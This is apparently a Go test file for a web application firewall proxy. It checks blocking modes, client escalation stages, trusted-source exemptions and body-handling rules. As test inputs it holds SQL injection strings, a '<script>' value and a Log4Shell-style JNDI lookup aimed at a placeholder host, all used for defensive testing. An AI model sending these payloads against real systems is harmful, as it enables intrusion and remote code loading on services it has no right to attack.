package proxy

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"testing"
	"time"

	"openwaf/internal/clients"
	"openwaf/internal/config"
	"openwaf/internal/events"
	"openwaf/internal/features"
	"openwaf/internal/policy"
)

// enforce puts a rule for /search?page= in force: a number of at most 4 digits.
func enforce(t *testing.T, p *Proxy, mode policy.Mode, rev int) {
	t.Helper()
	pol := policy.Default()
	pol.Version = p.policy.Current().Version + 1
	pol.Routes = map[string]*policy.Route{
		"GET /search": {
			Fields: map[string]*policy.Rule{"query:page": {Mode: mode, Rev: rev, Types: []features.Type{features.Int}, MaxLen: 4}},
			Params: &policy.Rule{Mode: policy.Score, Rev: 1},
		},
		"POST /comments": {Fields: map[string]*policy.Rule{"form:name": {Mode: policy.Block, Rev: 1, Allow: policy.Groups(features.Lower | features.Upper), Soft: policy.Groups(features.Apostrophe), MaxLen: 40}}},
	}
	b, _ := json.Marshal(pol)
	os.WriteFile(p.policyPath(), b, 0o600)
	if err := p.Reload(); err != nil {
		t.Fatal(err)
	}
}

func quiet(c *config.Config) { c.Backstop.Mode = "off" }

func stageOf(p *Proxy, addr string) int {
	r := httptest.NewRequest("GET", "/", nil)
	r.RemoteAddr = addr + ":1"
	return p.tracker.Decide(p.ids.Identify(r, p.now()), p.now()).Stage
}

func TestModes(t *testing.T) {
	t.Parallel()
	const attack, odd = "/search?page=1%20or%201=1", "/search?page=12345"
	for _, c := range []struct {
		mode         policy.Mode
		target       string
		status       int
		after5, many int // the client's stage after 5 and after 100 requests
	}{
		{policy.Shadow, attack, 200, 0, 0},
		{policy.Score, attack, 200, 2, 3},
		{policy.Block, attack, 403, 3, 4},
		{policy.Block, odd, 403, 1, 2},
		{policy.Score, odd, 200, 1, 2},
		{policy.Block, "/search?page=3", 200, 0, 0},
	} {
		p, _ := setup(t, shop, quiet)
		enforce(t, p, c.mode, 1)
		for i := range 100 {
			w := do(p, "GET", c.target, attacker, "")
			if i == 0 && w.Code != c.status {
				t.Errorf("%s %s: %d, want %d", c.mode, c.target, w.Code, c.status)
			}
			if got := stageOf(p, attacker); i == 4 && got != c.after5 {
				t.Errorf("%s %s: stage %d after 5, want %d", c.mode, c.target, got, c.after5)
			}
			if got := stageOf(p, attacker); got > c.many {
				t.Errorf("%s %s: reached stage %d, limit %d", c.mode, c.target, got, c.many)
				break
			}
		}
		if got := stageOf(p, attacker); got != c.many {
			t.Errorf("%s %s: stage %d after 100, want %d", c.mode, c.target, got, c.many)
		}
	}
}

func TestToleratedCharactersAreCheap(t *testing.T) {
	t.Parallel()
	p, _ := setup(t, shop, quiet)
	enforce(t, p, policy.Block, 1)
	for range 50 {
		if w := do(p, "POST", "/comments", visitor, "name=O%27Brien", "Content-Type", "application/x-www-form-urlencoded"); w.Code != 200 {
			t.Fatalf("O'Brien got %d", w.Code)
		}
	}
	if got := stageOf(p, visitor); got > 1 {
		t.Errorf("O'Brien is at stage %d", got)
	}
}

func TestStrictStageUsesTheBaseline(t *testing.T) {
	t.Parallel()
	for mode, want := range map[policy.Mode]int{policy.Shadow: 200, policy.Score: 403} {
		p, _ := setup(t, shop, quiet)
		enforce(t, p, mode, 1)
		r := httptest.NewRequest("GET", "/", nil)
		r.RemoteAddr = attacker + ":1"
		p.tracker.Charge(p.ids.Identify(r, p.now()), clients.Evidence{Kind: "test", Points: 40}, p.now())
		if w := do(p, "GET", "/search?page=12345", attacker, ""); w.Code != want {
			t.Errorf("%s: %d, want %d", mode, w.Code, want)
		}
		if w := do(p, "GET", "/search?page=3", attacker, ""); w.Code != 200 {
			t.Errorf("%s: a normal request got %d", mode, w.Code)
		}
	}
}

func TestExplainableRefusal(t *testing.T) {
	t.Parallel()
	p, _ := setup(t, shop, quiet)
	enforce(t, p, policy.Block, 7)
	ref := reRef.FindString(do(p, "GET", "/search?page=x%27", attacker, "").Body.String())
	p.Sync()
	e, err := events.Find(p.cfg.DataDir+"/events", ref)
	if err != nil {
		t.Fatal(err)
	}
	want := policy.Mismatch{Rule: "GET /search|query:page", Rev: 7, Kind: "type", Risky: true, Mode: policy.Block}
	if e.Action != "baseline" || len(e.Mis) != 1 || e.Mis[0] != want {
		t.Errorf("%+v", e)
	}
}

// regulars returns n established visitors in different networks, as cookies.
func regulars(t *testing.T, p *Proxy, c *clock, n int) (jars, addrs []string) {
	t.Helper()
	for i := range n {
		addr := fmt.Sprintf("203.0.%d.1", i)
		jar := cookies(p, addr)
		for range 21 {
			do(p, "GET", "/", addr, "", "Cookie", jar)
		}
		jars, addrs = append(jars, jar), append(addrs, addr)
	}
	c.advance(25 * time.Hour)
	return
}

func TestBreakerRescuesRegulars(t *testing.T) {
	t.Parallel()
	p, c := setup(t, shop, quiet)
	jars, addrs := regulars(t, p, c, 5)
	enforce(t, p, policy.Block, 1)
	get := func(i int, target string) int { return do(p, "GET", target, addrs[i], "", "Cookie", jars[i]).Code }

	for range 10 { // attacks never open it
		for i := range 4 {
			if get(i, "/search?page=1%27") == 200 {
				t.Fatal("an attack got through")
			}
		}
	}
	p, c = setup(t, shop, quiet)
	jars, addrs = regulars(t, p, c, 5)
	enforce(t, p, policy.Block, 1)
	for i, want := range []int{403, 403, 403, 200, 200} { // a release starts using longer numbers
		if got := get(i, "/search?page=12345"); got != want {
			t.Errorf("visitor %d: %d, want %d", i, got, want)
		}
	}
	for i := range 5 {
		if got := get(i, "/search?page=12345"); got != 200 {
			t.Errorf("visitor %d is still refused", i)
		}
	}
	if s := p.tracker.Snapshot(p.now()); s[0].Stage > 1 {
		t.Errorf("a regular was pushed to stage %d", s[0].Stage)
	}
}

func TestReleaseWindowForgivesNewParameters(t *testing.T) {
	t.Parallel()
	p, _ := setup(t, shop, quiet)
	enforce(t, p, policy.Block, 1)
	p.breaker.Release(p.now().Add(24 * time.Hour))
	for range 50 {
		do(p, "GET", "/search?brand=new", visitor, "")
	}
	if got := stageOf(p, visitor); got != 0 {
		t.Errorf("stage %d", got)
	}
}

func TestTrustedSources(t *testing.T) {
	t.Parallel()
	var got string
	p, _ := setup(t, func(w http.ResponseWriter, r *http.Request) {
		if r.UserAgent() != "openwaf-probe" {
			got = r.Header.Get("X-Test-Run")
		}
	}, quiet, func(c *config.Config) {
		c.TrustedSources = []string{"192.0.2.0/24", "header:X-Test-Run=s3cret-value-1"}
	})
	enforce(t, p, policy.Block, 1)
	const odd = "/search?page=x%27"
	for name, c := range map[string]struct {
		addr string
		hdr  []string
		want int
	}{
		"by address": {visitor, nil, 200}, "by header": {attacker, []string{"X-Test-Run", "s3cret-value-1"}, 200},
		"wrong secret": {"198.51.100.8", []string{"X-Test-Run", "s3cret-value-2"}, 403}, "stranger": {"198.51.100.9", nil, 403},
	} {
		if w := do(p, "GET", odd, c.addr, "", c.hdr...); w.Code != c.want {
			t.Errorf("%s: %d, want %d", name, w.Code, c.want)
		}
	}
	do(p, "GET", "/", attacker, "", "X-Test-Run", "s3cret-value-1")
	if got != "" {
		t.Error("the secret was passed on to the app")
	}
}

func TestUnreadableBodyCannotSkipTheRules(t *testing.T) {
	t.Parallel()
	p, _ := setup(t, shop, quiet)
	enforce(t, p, policy.Block, 1)
	big := "name=" + strings.Repeat("a", 30) + "&pad=" + strings.Repeat("x", 1<<20) + "&name=<script>" // past what is read
	if w := do(p, "POST", "/comments", attacker, big, "Content-Type", "application/x-www-form-urlencoded"); w.Code != 403 {
		t.Errorf("oversize: %d", w.Code)
	}
	if w := do(p, "POST", "/comments", "198.51.100.8", "name=ok", "Content-Type", "application/x-www-form-urlencoded", "Content-Encoding", "gzip"); w.Code != 403 {
		t.Errorf("claims to be compressed: %d", w.Code)
	}
	if w := do(p, "POST", "/comments", visitor, "name=ok", "Content-Type", "application/x-www-form-urlencoded"); w.Code != 200 {
		t.Errorf("ordinary: %d", w.Code)
	}
}

// Whether those whom a temporary rule refuses are attackers has to show in the
// log, or two unknown ones would look like honest visitors.
func TestAttackRulesLookAtWhatATemporaryRuleRefuses(t *testing.T) {
	t.Parallel()
	for _, mode := range []string{"shadow", "score"} {
		p, _ := setup(t, shop, func(c *config.Config) { c.Backstop.Mode = mode })
		pol := policy.Default()
		pol.Version = 5
		pol.Temporary = []policy.Pattern{{ID: "p1", Signs: policy.Groups(features.Dollar | features.Brace), Mode: policy.Block, Expires: p.now().Add(time.Hour)}}
		b, _ := json.Marshal(pol)
		os.WriteFile(p.policyPath(), b, 0o600)
		if err := p.Reload(); err != nil {
			t.Fatal(err)
		}
		p.aside = make(chan struct{}, 1) // as on a small server
		if w := do(p, "GET", "/search?q=%24%7Bjndi:ldap://x.example/a%7D", attacker, ""); w.Code != 403 {
			t.Fatalf("%s: %d", mode, w.Code)
		}
		do(p, "GET", "/search?q=it+costs+%24x+%7Breally%7D", "192.0.2.9", "")
		p.Close()
		attacked, honest := false, false
		segs, _ := events.Finished(p.cfg.DataDir + "/events")
		for _, seg := range segs {
			events.Read(p.cfg.DataDir+"/events/"+seg, func(e *events.Event) bool {
				attacked = attacked || (e.Action == "baseline" && e.Checked && len(e.Rules) > 0)
				honest = honest || (e.Action == "baseline" && e.Checked && len(e.Rules) == 0)
				return true
			})
		}
		if !attacked || !honest {
			t.Errorf("%s: attack noted %t, harmless one noted %t", mode, attacked, honest)
		}
		if got := stageOf(p, attacker); got != 1 { // charged for the refusal, and not once more
			t.Errorf("%s: stage %d after a single request", mode, got)
		}
	}
}

// put gives a proxy a policy.
func put(t *testing.T, p *Proxy, pol *policy.Policy) {
	t.Helper()
	b, _ := json.Marshal(pol)
	os.WriteFile(p.policyPath(), b, 0o600)
	if err := p.Reload(); err != nil {
		t.Fatal(err)
	}
}
